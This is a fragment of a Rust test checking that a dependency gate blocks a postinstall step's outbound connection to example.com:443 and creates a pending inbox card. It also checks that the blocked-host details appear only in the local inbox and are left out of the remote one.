    let DepsGate::Wait { task_id, .. } = wf
        .before_step_deps_check(&row, &wt_evil.worktree_id, StepClass::TestOrRun)
        .unwrap()
    else {
        panic!("expected Wait on GATE_BLOCKED");
    };
    let local_inbox = wf.task_inbox_local(json!({"state": "pending"})).unwrap();
    let card = local_inbox["tasks"]
        .as_array()
        .unwrap()
        .iter()
        .find(|t| t["task_id"] == task_id)
        .unwrap();
    assert_eq!(card["subject"]["kind"], GATE_BLOCKED);
    assert_eq!(card["subject"]["computer_only"], true);
    assert_eq!(
        card["subject"][LOCAL_BLOCKED_HOSTS][0]["host"],
        "example.com"
    );
    assert_eq!(card["subject"][LOCAL_BLOCKED_HOSTS][0]["port"], 443);
    assert_eq!(card["subject"][LOCAL_BLOCKED_HOSTS][0]["can_allow"], true);
    assert_eq!(card["subject"][LOCAL_DEFAULT_HOST_SCOPE], "project");
    assert!(card["subject"][LOCAL_SUMMARY]
        .as_str()
        .unwrap()
        .contains("example.com:443"));

    let remote_inbox = wf.task_inbox(json!({"state": "pending"})).unwrap();
    let remote_card = remote_inbox["tasks"]
        .as_array()
        .unwrap()
        .iter()
        .find(|t| t["task_id"] == task_id)
        .unwrap();
    assert!(remote_card["subject"].get(LOCAL_BLOCKED_HOSTS).is_none());
    assert!(!remote_card["summary"]
        .as_str()
        .unwrap()
        .contains("example.com"));
    println!(
        "[LIVE OK] Blocked postinstall card:\n  title: {}\n  local_blocked_hosts: {}\n  local_summary: {}",
        card["title"], card["subject"][LOCAL_BLOCKED_HOSTS], card["subject"][LOCAL_SUMMARY]
    );
}
